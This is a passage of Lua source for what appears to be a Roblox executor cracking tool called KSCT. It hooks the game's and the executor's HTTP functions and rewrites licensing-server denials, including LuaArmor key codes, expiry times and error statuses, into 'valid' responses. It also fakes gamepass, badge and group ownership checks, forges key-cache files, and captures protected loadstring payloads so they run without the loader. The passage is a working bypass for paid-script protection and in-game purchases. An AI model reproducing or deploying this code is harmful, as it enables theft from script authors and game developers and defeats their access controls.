                end
            end
        end
        return body
    end

    -- form-encoded body (key=...&x=...)
    if trimmed:find("=", 1, true) and not trimmed:find("[%s<>{}]") then
        local parts, changed, learned = {}, false, false
        for pairStr in (trimmed .. "&"):gmatch("([^&]*)&") do
            if pairStr ~= "" then
                local eq = pairStr:find("=", 1, true)
                local k = eq and pairStr:sub(1, eq - 1) or pairStr
                local v = eq and pairStr:sub(eq + 1) or ""
                if eq and isKeyField(k) then
                    if keyLooksReal(v) then
                        entry, learned = keyMemoryLearn(host, k:lower(), v, entry)
                    elseif keyLooksBlank(v) and entry and entry.value then
                        pairStr = k .. "=" .. entry.value
                        changed = true
                    end
                end
                parts[#parts + 1] = pairStr
            end
        end
        if changed then
            log(string.format("KEY-MEMORY | injected remembered key into %s body (%s)", host, entry.field))
            return table.concat(parts, "&")
        end
    end
    return body
end

local function keyMemoryRewriteOptions(options)
    if not CONFIG.rememberKeys or type(options) ~= "table" then return options end
    local body = options.Body or options.body
    local newBody = keyMemoryRewriteBody(options.Url or options.url or options.URL, body)
    if newBody ~= body then
        local copy = {}
        for k, v in pairs(options) do copy[k] = v end
        if copy.Body ~= nil then copy.Body = newBody end
        if copy.body ~= nil then copy.body = newBody end
        return copy
    end
    return options
end

local function deriveJsonSpoof(decoded, url)
    local changed = false
    local now = os.time()
    local function walk(t)
        for k, v in pairs(t) do
            if type(v) == "table" then
                walk(v)
            else
                local lk = tostring(k):lower()
                local cls = classifyKey(lk)
                if type(v) == "boolean" then
                    if cls == "pos" and v == false then
                        t[k] = true; changed = true
                    elseif cls == "neg" and v == true then
                        t[k] = false; changed = true
                    end
                elseif type(v) == "string" then
                    local lv = v:lower()
                    local up = v:upper()
                    if (lk == "code" or lk == "status" or lk == "result") and up ~= "KEY_VALID" and up:match("^KEY_") then
                        -- LuaArmor check_key code (KEY_INVALID, KEY_EXPIRED, KEY_HWID_LOCKED, ...) -> KEY_VALID
                        t[k] = "KEY_VALID"; changed = true
                    elseif lk == "code" and up:match("^[A-Z][A-Z0-9_]+$") and up ~= "OK" and up ~= "SUCCESS"
                        and (up:find("ERROR", 1, true) or up:find("INVALID", 1, true) or up:find("EXPIRED", 1, true)
                             or up:find("LOCKED", 1, true) or up:find("BANNED", 1, true) or up:find("MISMATCH", 1, true)
                             or up:find("NOT_FOUND", 1, true) or up:find("DENIED", 1, true) or up:find("FAIL", 1, true)) then
                        t[k] = "KEY_VALID"; changed = true
                    elseif isBadWord(lv) then
                        if cls == "pos" then
                            t[k] = booleanish(lv) or "valid"; changed = true
                        elseif cls == "neg" then
                            t[k] = nil; changed = true
                        elseif OUTCOME_KEYS[lk] then
                            t[k] = "valid"; changed = true
                        end
                    end
                elseif type(v) == "number" then
                    if cls == "pos" and v == 0 then
                        t[k] = 1; changed = true
                    elseif cls == "neg" and v == 1 then
                        t[k] = 0; changed = true
                    elseif v >= 400 and v < 600 and (lk:find("code", 1, true) or lk:find("status", 1, true)) then
                        t[k] = 200; changed = true
                    elseif (lk:find("expir", 1, true) or lk:find("valid_until", 1, true) or lk:find("validuntil", 1, true))
                        and v > 1000000000 and v < now then
                        t[k] = now + 31536000; changed = true
                    end
                end
            end
        end
    end
    walk(decoded)
    if not changed then return nil end
    if url then
        local merged = mergeTemplate(decoded, url)
        if merged > 0 then
            log(string.format("  TEMPLATE-MERGE | +%d fields from last success on %s", merged, tostring(pathKeyOf(url))))
            if tostring(url):lower():find("auth", 1, true) then authMergeSeen = true end
        end
        local added = synthesizeFields(decoded, url)
        if added > 0 then
            log(string.format("  SYNTH | +%d fields for %s", added, tostring(pathKeyOf(url))))
        end
    end
    local ok, encoded = pcall(function() return HttpService:JSONEncode(decoded) end)
    if ok and type(encoded) == "string" then return encoded end
    return nil
end

local function deriveSpoof(body, url, depth)
    if type(body) ~= "string" then return nil end
    local trimmed = body:match("^%s*(.-)%s*$")
    if trimmed == "" then return nil end
    depth = depth or 0

    local ok, decoded = pcall(function() return HttpService:JSONDecode(trimmed) end)
    if ok and type(decoded) == "table" then
        return deriveJsonSpoof(decoded, url)
    end

    if CONFIG.extraFormats then
        local form = deriveFormSpoof(trimmed)
        if form then return form end
        local markup = deriveMarkupSpoof(trimmed)
        if markup then return markup end
        local luaTbl = deriveLuaTableSpoof(trimmed)
        if luaTbl then return luaTbl end
    end

    local lower = trimmed:lower()
    -- plain-word responses only: a short status token, never a script body
    if #trimmed <= 64 and isBadWord(lower) then return "true" end

    -- base64-wrapped JSON or status word (one level only)
    if CONFIG.extraFormats and depth == 0 and #trimmed >= 8 and #trimmed <= 16384 and #trimmed % 4 == 0
        and trimmed:match("^[A-Za-z0-9+/]+=*$") then
        local raw = b64decode(trimmed)
        if raw and #raw >= 4 and raw:match("^[%g%s]+$") then
            local inner = deriveSpoof(raw, url, 1)
            if inner and inner ~= raw then return b64encode(inner) end
        end
    end
    return nil
end

local function suggestSpoof(body)
    if not CONFIG.suggest or type(body) ~= "string" or body == "" then return end
    local candidate = deriveSpoof(body)
    if not candidate or candidate == body then return end
    if candidate == "true" then
        log('  SUGGEST plain spoof -> "true"')
    else
        log("  SUGGEST spoof -> " .. snippet(candidate, 300))
    end
end

-- http dispatch ---------------------------------------------------------------

local function findSpoof(url, method)
    local lowerUrl = tostring(url):lower()
    local wantMethod = tostring(method or "GET"):upper()
    for i = #CONFIG.rules, 1, -1 do
        local rule = CONFIG.rules[i]
        if rule.match and lowerUrl:find(tostring(rule.match):lower(), 1, true) then
            if (not rule.method) or (tostring(rule.method):upper() == wantMethod) then
                return rule.body
            end
        end
    end
    if CONFIG.autoTrue then
        for _, pat in ipairs(CONFIG.autoPatterns) do
            if lowerUrl:find(pat, 1, true) then return "true" end
        end
    end
    return nil
end

local function matchesAuto(url)
    local lower = tostring(url):lower()
    for _, pat in ipairs(CONFIG.autoPatterns) do
        if lower:find(pat, 1, true) then return true end
    end
    return false
end

local function noteBody(kind, res)
    if type(res) == "string" then
        log(string.format("  <- %s | %d bytes | %s", kind or "body", #res, snippet(res)))
        suggestSpoof(res)
    elseif type(res) == "table" then
        local body = res.Body or res.body
        local status = res.StatusCode or res.status
        if type(body) == "string" then
            log(string.format("  <- status=%s | %d bytes | %s", tostring(status or "?"), #body, snippet(body)))
            suggestSpoof(body)
        else
            log(string.format("  <- table response (status=%s)", tostring(status or "?")))
        end
    elseif res ~= nil then
        log("  <- " .. snippet(res))
    end
end

local function applySpoofToTable(res, spoofed)
    local copy = {}
    for k, v in pairs(res) do copy[k] = v end
    if copy.Body ~= nil or copy.body == nil then copy.Body = spoofed end
    if copy.body ~= nil then copy.body = spoofed end
    if copy.Success ~= nil or copy.success == nil then copy.Success = true end
    if copy.success ~= nil then copy.success = true end
    if copy.StatusCode ~= nil or copy.status_code == nil then copy.StatusCode = 200 end
    if copy.status_code ~= nil then copy.status_code = 200 end
    if copy.StatusMessage ~= nil then copy.StatusMessage = "OK" end
    return copy
end

local function makeSpoofResponse(spoofed)
    return { Success = true, StatusCode = 200, StatusMessage = "OK", Headers = {},
             Body = spoofed, body = spoofed, success = true, status_code = 200 }
end

-- called after every REAL http response: logs it, then (autoCrack) derives the
-- flipped "valid" body, installs a replay rule for the endpoint and returns the
-- spoofed body in place of the real one so the loader passes on the first run.
local function processResponse(kind, url, method, res)
    method = tostring(method or "GET"):upper()
    noteBody(kind, res)
    if not CONFIG.autoCrack then return res end

    local body, isTable
    if type(res) == "string" then
        body = res
    elseif type(res) == "table" then
        isTable = true
        body = res.Body or res.body
    end
    if type(body) ~= "string" then return res end

    -- a refused payload download after a spoofed login means the gate is server-side
    if authMergeSeen and not serverGateLogged then
        local st = isTable and tonumber(res.StatusCode or res.status_code or res.status) or nil
        local lowBody = body:lower()
        if st and st >= 400 and (lowBody:find("forbidden", 1, true) or lowBody:find("not allowed", 1, true)
            or lowBody:find("denied", 1, true)) then
            serverGateLogged = true
            log("SERVER-GATE | auth spoofed client-side, but the script body download was refused (status "
                .. tostring(st) .. "). The server only releases the body to a server-valid key — "
                .. "no client-side spoof can produce it. Get a real key or wait for a keyless window.")
        end
    end

    learnKeyFormat(body, url)
    local spoofed = deriveSpoof(body, url)
    if not spoofed or spoofed == body then
        local trimmed = body:match("^%s*(.-)%s*$")
        local okDec, dec = pcall(function() return HttpService:JSONDecode(trimmed) end)
        if okDec and type(dec) == "table" and looksSuccessful(dec) then
            rememberTemplate(url, dec)
        end
        if matchesAuto(url) then
            log("  AUTO-CRACK: response not a recognizable deny (manual rule: KSCT.crack)")
        end
        return res
    end

    local endpoint = tostring(url):gsub("%?.*$", "")
    table.insert(CONFIG.rules, { match = endpoint, body = spoofed, method = method, auto = true })
    CONFIG.spoof = true
    if saveMemory then saveMemory() end
    log(string.format("AUTO-CRACK [%s %s] %s | %s -> %s", method, kind, endpoint,
        snippet(body, 80), snippet(spoofed, 140)))

    if isTable then return applySpoofToTable(res, spoofed) end
    return spoofed
end

-- one funnel for every HTTP sink ------------------------------------------------

local function handleHttpCall(kind, url, method, realCall, tableShape)
    method = tostring(method or "GET"):upper()
    if CONFIG.spoof then
        local spoofed = findSpoof(url, method)
        if spoofed ~= nil then
            log(string.format("SPOOF [%s %s] %s -> %s", method, kind, tostring(url), snippet(spoofed, 140)))
            if tableShape then return makeSpoofResponse(spoofed) end
            return spoofed
        end
    end
    log(string.format("HTTP [%s %s] %s", method, kind, tostring(url)))
    local ok, res = pcall(realCall)
    if not ok then
        if CONFIG.spoofOnError and matchesAuto(url) then
            local endpoint = tostring(url):gsub("%?.*$", "")
            table.insert(CONFIG.rules, { match = endpoint, body = "true", method = method, auto = true })
            CONFIG.spoof = true
            if saveMemory then saveMemory() end
            log(string.format("AUTO-CRACK-ERR [%s %s] %s | %s -> \"true\"", method, kind, endpoint, snippet(res, 100)))
            if tableShape then return makeSpoofResponse("true") end
            return "true"
        end
        error(res, 0)
    end
    return processResponse(kind, url, method, res)
end

-- game:HttpGet / HttpGetAsync / HttpPost / HttpPostAsync ------------------------

local function installGameHttpHooks()
    if type(hookFn) ~= "function" then return end
    for _, methodName in ipairs({ "HttpGet", "HttpGetAsync", "HttpPost", "HttpPostAsync" }) do
        local fn = game[methodName]
        if type(fn) == "function" then
            local isPost = (methodName == "HttpPost" or methodName == "HttpPostAsync")
            local ok = hookViaHookFn(fn, function(callOrig)
                if isPost then
                    return function(self, url, data, ...)
                        local va = table.pack(...)
                        data = keyMemoryRewriteBody(url, data)
                        if data ~= nil then log("  > body: " .. snippet(data, 140)) end
                        return handleHttpCall(methodName, url, "POST", function()
                            return callOrig(self, url, data, table.unpack(va, 1, va.n))
                        end, false)
                    end
                end
                return function(self, url, ...)
                    local va = table.pack(...)
                    return handleHttpCall(methodName, url, "GET", function()
                        return callOrig(self, url, table.unpack(va, 1, va.n))
                    end, false)
                end
            end)
            if ok then
                HOOKS.gameHttp = HOOKS.gameHttp + 1
            else
                log("hookfunction failed on game." .. methodName)
            end
        end
    end
end

-- fallback: hook the __index metamethod on game when hookfunction is absent ----

local function installGameHttpIndexFallback()
    if HOOKS.gameHttp > 0 or type(hookMeta) ~= "function" then return end
    local oldIndex
    local ok = pcall(function()
        oldIndex = hookMeta(game, "__index", function(self, key)
            local value = oldIndex(self, key)
            local isGet = (key == "HttpGet" or key == "HttpGetAsync")
            local isPost = (key == "HttpPost" or key == "HttpPostAsync")
            if (isGet or isPost) and type(value) == "function" then
                if isPost then
                    return protect(function(inst, url, data, ...)
                        local va = table.pack(...)
                        data = keyMemoryRewriteBody(url, data)
                        if data ~= nil then log("  > body: " .. snippet(data, 140)) end
                        return handleHttpCall(key, url, "POST", function()
                            return value(inst, url, data, table.unpack(va, 1, va.n))
                        end, false)
                    end)
                end
                return protect(function(inst, url, ...)
                    local va = table.pack(...)
                    return handleHttpCall(key, url, "GET", function()
                        return value(inst, url, table.unpack(va, 1, va.n))
                    end, false)
                end)
            end
            return value
        end)
    end)
    if ok and oldIndex ~= nil then
        HOOKS.gameHttp = 1
    elseif not ok then
        log("hookmetamethod(game.__index) failed: " .. tostring(oldIndex))
    end
end

-- HttpService:GetAsync / PostAsync / RequestAsync ------------------------------

local function installHttpServiceHooks()
    if type(hookFn) ~= "function" then return end

    local getFn = HttpService.GetAsync
    if type(getFn) == "function" then
        local ok = hookViaHookFn(getFn, function(callOrig)
            return function(self, url, ...)
                local va = table.pack(...)
                return handleHttpCall("HttpService.GetAsync", url, "GET", function()
                    return callOrig(self, url, table.unpack(va, 1, va.n))
                end, false)
            end
        end)
        if ok then HOOKS.httpService = HOOKS.httpService + 1 else log("hook GetAsync failed") end
    end

    local postFn = HttpService.PostAsync
    if type(postFn) == "function" then
        local ok = hookViaHookFn(postFn, function(callOrig)
            return function(self, url, data, ...)
                local va = table.pack(...)
                data = keyMemoryRewriteBody(url, data)
                if data ~= nil then log("  > body: " .. snippet(data, 140)) end
                return handleHttpCall("HttpService.PostAsync", url, "POST", function()
                    return callOrig(self, url, data, table.unpack(va, 1, va.n))
                end, false)
            end
        end)
        if ok then HOOKS.httpService = HOOKS.httpService + 1 else log("hook PostAsync failed") end
    end

    local reqFn = HttpService.RequestAsync
    if type(reqFn) == "function" then
        local ok = hookViaHookFn(reqFn, function(callOrig)
            return function(self, options, ...)
                local va = table.pack(...)
                local opts = type(options) == "table" and options or {}
                local url = opts.Url or opts.url or "?"
                local method = opts.Method or opts.method or "GET"
                options = keyMemoryRewriteOptions(options)
                opts = type(options) == "table" and options or {}
                if opts.Body ~= nil or opts.body ~= nil then
                    log("  > body: " .. snippet(opts.Body or opts.body, 140))
                end
                return handleHttpCall("HttpService.RequestAsync", url, method, function()
                    return callOrig(self, options, table.unpack(va, 1, va.n))
                end, true)
            end
        end)
        if ok then HOOKS.httpService = HOOKS.httpService + 1 else log("hook RequestAsync failed") end
    end
end

-- executor request globals: request / http_request / <holder>.request ----------

local wrappedContainers = setmetatable({}, { __mode = "k" })

local function wrapRequestFunction(container, key, label)
    local fn = container[key]
    if type(fn) ~= "function" then return false end
    local wrapper = protect(function(options, ...)
        local va = table.pack(...)
        local opts = type(options) == "table" and options or {}
        local url = opts.Url or opts.url or opts.URL or "?"
        local method = opts.Method or opts.method or "GET"
        options = keyMemoryRewriteOptions(options)
        opts = type(options) == "table" and options or {}
        if opts.Body ~= nil or opts.body ~= nil then
            log("  > body: " .. snippet(opts.Body or opts.body, 140))
        end
        return handleHttpCall(label, url, method, function()
            return fn(options, table.unpack(va, 1, va.n))
        end, true)
    end)
    local okSet = pcall(function() container[key] = wrapper end)
    if not okSet or container[key] ~= wrapper then
        log("wrap failed: " .. label)
        return false
    end
    wrappedContainers[container] = true
    log("wrapped " .. label)
    HOOKS.request = HOOKS.request + 1
    return true
end

local function wrapRequestCallable(tbl, label)
    if type(hookMeta) ~= "function" then return false end
    local mt = getmetatable(tbl)
    if type(mt) ~= "table" or type(mt.__call) ~= "function" then return false end
    local oldCall
    local ok = pcall(function()
        oldCall = hookMeta(tbl, "__call", protect(function(self2, options, ...)
            local va = table.pack(...)
            local opts = type(options) == "table" and options or {}
            local url = opts.Url or opts.url or opts.URL or "?"
            local method = opts.Method or opts.method or "GET"
            options = keyMemoryRewriteOptions(options)
            return handleHttpCall(label, url, method, function()
                return oldCall(self2, options, table.unpack(va, 1, va.n))
            end, true)
        end))
    end)
    if ok then
        HOOKS.request = HOOKS.request + 1
        wrappedContainers[tbl] = true
    end
    return ok
end

local function installRequestHooks()
    for _, name in ipairs({ "request", "http_request", "httprequest" }) do
        local holder = env
        local v = env[name]
        if v == nil then holder = _G; v = _G[name] end
        if type(v) == "function" then
            wrapRequestFunction(holder, name, name)
        elseif type(v) == "table" then
            if type(v.request) == "function" then
                wrapRequestFunction(v, "request", name .. ".request")
            end
            wrapRequestCallable(v, name)
        end
    end
    for _, holderName in ipairs({ "syn", "Synapse", "http", "krnl", "Krnl", "fluxus", "evon", "delta", "wave", "awp",
                                  "solara", "xeno", "swift", "sirius", "trigon", "argon", "potassium",
                                  "scriptware", "macsploit", "hydrogen", "Nihon", "sersyn", "ryzen" }) do
        local t = env[holderName]
        if type(t) == "table" and type(t.request) == "function" and not wrappedContainers[t] then
            wrapRequestFunction(t, "request", holderName .. ".request")
        end
    end
    -- unknown executors: any env table exposing .request gets wrapped too
    local scanOk, scanned = pcall(function()
        local n = 0
        for name, t in pairs(env) do
            if type(t) == "table" and type(t.request) == "function" and not wrappedContainers[t] then
                if wrapRequestFunction(t, "request", tostring(name) .. ".request") then n = n + 1 end
            end
        end
        return n
    end)
    if scanOk and scanned and scanned > 0 then
        log("dynamic holder scan wrapped " .. tostring(scanned) .. " extra request table(s)")
    end
end

-- ownership gates: gamepass / asset / badge / group ------------------------------

local function installOwnershipHooks()
    if not CONFIG.spoofOwnership or type(hookFn) ~= "function" then return end

    local okMs, MarketplaceService = pcall(function() return game:GetService("MarketplaceService") end)
    if okMs and MarketplaceService then
        for _, methodName in ipairs({ "UserOwnsGamePassAsync", "PlayerOwnsAsset", "PlayerOwnsBundle",
                                      "UserOwnsItem", "UserOwnsAsset" }) do
            local fn = MarketplaceService[methodName]
            if type(fn) == "function" then
                local ok = hookViaHookFn(fn, function()
                    return function() return true end
                end)
                if ok then HOOKS.ownership = HOOKS.ownership + 1 end
            end
        end
    end

    local okBs, BadgeService = pcall(function() return game:GetService("BadgeService") end)
    if okBs and BadgeService then
        for _, methodName in ipairs({ "UserHasBadgeAsync", "UserHasBadge" }) do
            local fn = BadgeService[methodName]
            if type(fn) == "function" then
                local ok = hookViaHookFn(fn, function()
                    return function() return true end
                end)
                if ok then HOOKS.ownership = HOOKS.ownership + 1 end
            end
        end
    end

    -- group gates ride the __namecall metamethod: IsInGroup -> true, GetRankInGroup -> 255
    if type(hookMeta) == "function" and type(getnamecallmethod) == "function" then
        local okName = pcall(function()
            local oldNamecall
            oldNamecall = hookMeta(game, "__namecall", function(self2, ...)
                local m = getnamecallmethod()
                if m == "IsInGroup" then return true end
                if m == "GetRankInGroup" then return 255 end
                if m == "GetRoleInGroup" then return "Owner" end
                return oldNamecall(self2, ...)
            end)
            return oldNamecall ~= nil
        end)
        if okName then HOOKS.namecall = HOOKS.namecall + 1 end
    end
end

-- key cache file gates: isfile / readfile ----------------------------------------

local function isKeyPath(path)
    local p = tostring(path):lower()
    for _, pat in ipairs(CONFIG.keyFilePatterns) do
        if p:find(pat, 1, true) then return true end
    end
    return false
end

local function installKeyFileHooks()
    if not CONFIG.spoofKeyFiles then return end
    local function setGlobal(name, fn)
        pcall(function() env[name] = fn end)
        if _G ~= env then pcall(function() _G[name] = fn end) end
    end

    if type(isfile) == "function" then
        local origIsfile = isfile
        local wrapped = protect(function(path)
            local ok, res = pcall(origIsfile, path)
            if ok and res then return true end
            if isKeyPath(path) then return true end
            return ok and res or false
        end)
        setGlobal("isfile", wrapped)
        HOOKS.files = HOOKS.files + 1
        log("hooked isfile")
    end

    if type(readfile) == "function" then
        local origReadfile = readfile
        local wrapped = protect(function(path)
            local ok, data = pcall(origReadfile, path)
            if ok and type(data) == "string" and #data > 0 then return data end
            if isKeyPath(path) then
                if tostring(path):lower():match("%.json$") then
                    -- key-cache JSON (e.g. pistonwarekey.json: {key=..., saved=...})
                    return string.format('{"key":"%s","saved":%d}', CONFIG.fakeKey, os.time())
                end
                return CONFIG.fakeKey
            end
            if ok then return data end
            error(data, 0)
        end)
        setGlobal("readfile", wrapped)
        HOOKS.files = HOOKS.files + 1
        log("hooked readfile")
    end
end

-- execution sinks: loadstring / loadfile / dofile -------------------------------

local baselineLoadstring = env.loadstring
if type(baselineLoadstring) ~= "function" then baselineLoadstring = _G.loadstring end

local function installLoadstringHook()
    if not CONFIG.captureLoadstring then return end
    local fn = baselineLoadstring
    if type(fn) ~= "function" then
        log("loadstring not present in this executor")
        return
    end
    local hooked = hookViaHookFn(fn, function(callOrig)
        return function(code, chunkname, ...)
            local va = table.pack(...)
            if not captureSuppressed then capturePayload(code, chunkname, "loadstring") end
            return callOrig(code, chunkname, table.unpack(va, 1, va.n))
        end
    end)
    if not hooked then
        local wrapper = protect(function(code, chunkname, ...)
            if not captureSuppressed then capturePayload(code, chunkname, "loadstring") end
            return fn(code, chunkname, ...)
        end)
        env.loadstring = wrapper
        if _G ~= env then _G.loadstring = wrapper end
        hooked = true
    end
    if hooked then
        HOOKS.sinks = HOOKS.sinks + 1
        log("sink hooked: loadstring")
    else
        log("loadstring hook failed")
    end
end

local function wrapSinkFile(name)
    local fn = env[name]
    if type(fn) ~= "function" then return end
    env[name] = protect(function(path, ...)
        local va = table.pack(...)
        if type(readfile) == "function" and not captureSuppressed then
            local ok, data = pcall(readfile, path)
            if ok and type(data) == "string" then
                capturePayload(data, tostring(path), name)
            end
        end
        return fn(path, table.unpack(va, 1, va.n))
    end)
    HOOKS.sinks = HOOKS.sinks + 1
    log("sink hooked: " .. name)
end

local function installSinkHooks()
    installLoadstringHook()
    if CONFIG.captureLoadfile then
        wrapSinkFile("loadfile")
        wrapSinkFile("dofile")
    end
end

-- gc string dump fallback (embedded / interpreted payloads) --------------------

local function collectStrings()
    if type(getgc) ~= "function" then return {} end
    local ok, objects = pcall(getgc, true)
    if not ok or type(objects) ~= "table" then return {} end
    local strings, seen = {}, {}
    for _, v in ipairs(objects) do
        if type(v) == "string" and not seen[v] then
            seen[v] = true
            strings[#strings + 1] = v
        end
    end
    return strings
end

local function dumpGC(minLen, limit)
    minLen = minLen or 512
    limit = limit or 20
    local strings = collectStrings()
    table.sort(strings, function(a, b) return #a > #b end)
    local dumped = 0
    for _, s in ipairs(strings) do
        if #s >= minLen then
            dumped = dumped + 1
            local path = CONFIG.capturePrefix .. "_gc_" .. dumped .. ".lua"
            if type(writefile) == "function" then pcall(writefile, path, s) end
            log(string.format("GC #%d | %d bytes -> %s | %s", dumped, #s, path, snippet(s, 100)))
            if dumped >= limit then break end
        end
    end
    if dumped == 0 then log("dumpGC: no string >= " .. tostring(minLen) .. " bytes") end
    return dumped
end

-- static scan of a loader source ------------------------------------------------

local function scanSource(source, label)
    source = tostring(source or "")
    label = label or "source"
    local seen, urls = {}, {}
    for u in source:gmatch("https?://[%w%._%-%?&=:/#~%%+]+") do
        if not seen[u] then seen[u] = true; urls[#urls + 1] = u end
    end
    log(string.format("SCAN %s | %d bytes | %d URLs", label, #source, #urls))
    for _, u in ipairs(urls) do log("  URL " .. u) end

    local hits, shown, lineNo = 0, 0, 0
    for line in source:gmatch("[^\r\n]+") do
        lineNo = lineNo + 1
        local low = line:lower()
        if low:find("key", 1, true) or low:find("valid", 1, true) or low:find("verify", 1, true)
            or low:find("check", 1, true) or low:find("httpget", 1, true) or low:find("loadstring", 1, true)
            or low:find("hwid", 1, true) or low:find("whitelist", 1, true) or low:find("request", 1, true)
            or low:find("getgenv", 1, true) then
            hits = hits + 1
            if shown < 60 then
                shown = shown + 1
                log(string.format("  %04d: %s", lineNo, snippet(line, 160)))
            end
        end
    end
    if hits > shown then log("  ... " .. (hits - shown) .. " more candidate lines not shown") end
    return hits
end

-- run a captured payload without the loader -------------------------------------

local function runCaptured(n)
    local idx = n or payloadCount
    local entry = captured[idx]
    if not entry then log("runCaptured: no capture #" .. tostring(idx)); return false end
    if type(baselineLoadstring) ~= "function" then
        log("runCaptured: loadstring unavailable in this executor")
        return false
    end
    log("runCaptured #" .. idx .. " | " .. #entry.code .. " bytes")
    local compiled
    captureSuppressed = true
    local ok, err = pcall(function()
        local fn, perr = baselineLoadstring(entry.code, entry.chunk or ("=captured_" .. idx))
        if not fn then error(perr) end
        compiled = fn
    end)
    captureSuppressed = false
    if not ok then log("runCaptured compile error: " .. tostring(err)); return false end
    local ran, runErr = pcall(compiled)
    if not ran then log("runCaptured runtime error: " .. tostring(runErr)); return false end
    return true
end

-- persistent memory: rules, templates, key format, remembered keys ---------------

local lastSavedMemory = nil

local function memoryEncode()
    local out = { version = 1, savedAt = os.time(), fakeKey = CONFIG.fakeKey,
                  keyTemplate = learnedKeyTemplate, rules = {}, templates = {}, keys = {} }
    for _, rule in ipairs(CONFIG.rules) do
        if type(rule.match) == "string" and type(rule.body) == "string" then
            out.rules[#out.rules + 1] = { match = rule.match, body = rule.body, method = rule.method }
        end
    end
    local n = 0
    for key, tpl in pairs(templates) do
        n = n + 1
        if n > (CONFIG.maxTemplates or 64) then break end
        out.templates[key] = tpl
    end
    for host, k in pairs(memoryKeys) do out.keys[host] = k end
    local ok, encoded = pcall(function() return HttpService:JSONEncode(out) end)
    if ok and type(encoded) == "string" then return encoded end
    return nil
end

saveMemory = function()
    if not CONFIG.rememberCracks then return false end
    if type(writefile) ~= "function" then return false end
    local encoded = memoryEncode()
    if not encoded or encoded == lastSavedMemory then return false end
    local ok = pcall(writefile, CONFIG.memoryFile, encoded)
    if ok then lastSavedMemory = encoded end
    return ok and true or false
end

local function loadMemory()
    if type(readfile) ~= "function" then return 0, 0 end
    local ok, raw = pcall(readfile, CONFIG.memoryFile)
    if not ok or type(raw) ~= "string" or #raw == 0 then return 0, 0 end
    local okd, data = pcall(function() return HttpService:JSONDecode(raw) end)
    if not okd or type(data) ~= "table" then return 0, 0 end
    local addedRules, addedTemplates = 0, 0
    if type(data.rules) == "table" then
        for _, r in ipairs(data.rules) do
            if type(r) == "table" and type(r.match) == "string" and type(r.body) == "string" then
                local exists = false
                for _, cur in ipairs(CONFIG.rules) do
                    if cur.match == r.match and (cur.method or "") == (r.method or "") then exists = true; break end
                end
                if not exists then
                    table.insert(CONFIG.rules, { match = r.match, body = r.body, method = r.method, restored = true })
                    addedRules = addedRules + 1
                end
            end
        end
    end
    if type(data.templates) == "table" then
        for k, tpl in pairs(data.templates) do
            if type(k) == "string" and type(tpl) == "table" and templates[k] == nil
                and templateCount < (CONFIG.maxTemplates or 64) then
                templates[k] = deepCopy(tpl)
                templateCount = templateCount + 1
                addedTemplates = addedTemplates + 1
            end
        end
    end
    if type(data.keyTemplate) == "string" and data.keyTemplate ~= "" then
        learnedKeyTemplate = data.keyTemplate
        if type(data.fakeKey) == "string" and data.fakeKey ~= "" then
            CONFIG.fakeKey = data.fakeKey
        else
            CONFIG.fakeKey = generateFromTemplate(data.keyTemplate)
        end
    elseif type(data.fakeKey) == "string" and data.fakeKey ~= "" then
        CONFIG.fakeKey = data.fakeKey
    end
    if type(data.keys) == "table" then
        for host, k in pairs(data.keys) do
            if type(host) == "string" and type(k) == "table" and type(k.value) == "string" then
                memoryKeys[host] = { field = k.field, value = k.value, at = k.at }
            end
        end
    end
    if addedRules > 0 then CONFIG.spoof = true end
    lastSavedMemory = raw
    return addedRules, addedTemplates
end

local okRestore, restoredRules, restoredTemplates = pcall(loadMemory)
if not okRestore then
    log("MEMORY | load failed: " .. tostring(restoredRules))
    restoredRules, restoredTemplates = 0, 0
end
if restoredRules > 0 or restoredTemplates > 0 then
    log(string.format("MEMORY | restored %d rules, %d templates, %d remembered keys from %s",
        restoredRules, restoredTemplates, keyMemoryCount(), CONFIG.memoryFile))
end

-- install everything -------------------------------------------------------------
-- every stage runs inside pcall: one broken hook must not kill the rest of KSCT.
-- a failing stage logs INSTALL-FAIL with the error and the script still arms.

log("boot v4.7 — installing hooks")

local installStages = {
    { "gameHttpHooks", installGameHttpHooks },
    { "gameHttpIndexFallback", installGameHttpIndexFallback },
    { "httpServiceHooks", installHttpServiceHooks },
    { "requestHooks", installRequestHooks },
    { "ownershipHooks", installOwnershipHooks },
    { "keyFileHooks", installKeyFileHooks },
    { "sinkHooks", installSinkHooks },
}
for _, stage in ipairs(installStages) do
    local ok, err = pcall(stage[2])
    if not ok then
        log("INSTALL-FAIL | " .. stage[1] .. " | " .. tostring(err))
    end
end

-- control surface ----------------------------------------------------------------

env.KSCT = {
    config = CONFIG,
    captured = captured,
    hooks = HOOKS,
    log = log,
    snippet = snippet,

    status = function()
        local backend = hookFn and "hookfunction" or (hookMeta and "hookmetamethod" or "none")
        log(string.format("status | autoCrack=%s spoof=%s autoTrue=%s errSpoof=%s ownership=%s keyFiles=%s | rules=%d captures=%d | backend=%s | hooks game=%d http=%d request=%d ownership=%d files=%d sinks=%d namecall=%d",
            tostring(CONFIG.autoCrack), tostring(CONFIG.spoof), tostring(CONFIG.autoTrue), tostring(CONFIG.spoofOnError),
            tostring(CONFIG.spoofOwnership), tostring(CONFIG.spoofKeyFiles), #CONFIG.rules, #captured, backend,
            HOOKS.gameHttp, HOOKS.httpService, HOOKS.request, HOOKS.ownership, HOOKS.files, HOOKS.sinks, HOOKS.namecall))
    end,

    addRule = function(match, body, method)
        table.insert(CONFIG.rules, { match = match, body = body, method = method })
        if saveMemory then saveMemory() end
        log("rule + " .. tostring(match) .. " -> " .. snippet(body, 80))
        return #CONFIG.rules
    end,

    clearRules = function()
        for i = #CONFIG.rules, 1, -1 do table.remove(CONFIG.rules, i) end
        log("rules cleared")
    end,

    setSpoof = function(v)
        CONFIG.spoof = v and true or false
        log("spoof=" .. tostring(CONFIG.spoof))
    end,

    setAuto = function(v)
        CONFIG.autoCrack = v and true or false
        log("autoCrack=" .. tostring(CONFIG.autoCrack))
    end,

    setAutoTrue = function(v)
        CONFIG.autoTrue = v and true or false
        if CONFIG.autoTrue then CONFIG.spoof = true end
        log("autoTrue=" .. tostring(CONFIG.autoTrue) .. " spoof=" .. tostring(CONFIG.spoof))
    end,

    setOwnership = function(v)
        CONFIG.spoofOwnership = v and true or false
        log("spoofOwnership=" .. tostring(CONFIG.spoofOwnership) .. " (takes effect on next reload)")
    end,

    setKeyFiles = function(v)
        CONFIG.spoofKeyFiles = v and true or false
        log("spoofKeyFiles=" .. tostring(CONFIG.spoofKeyFiles))
    end,

    telemetry = function(url)
        if url then CONFIG.telemetryUrls = { url } end
        log("telemetry -> " .. table.concat(CONFIG.telemetryUrls, " , "))
    end,

    telemetryOff = function()
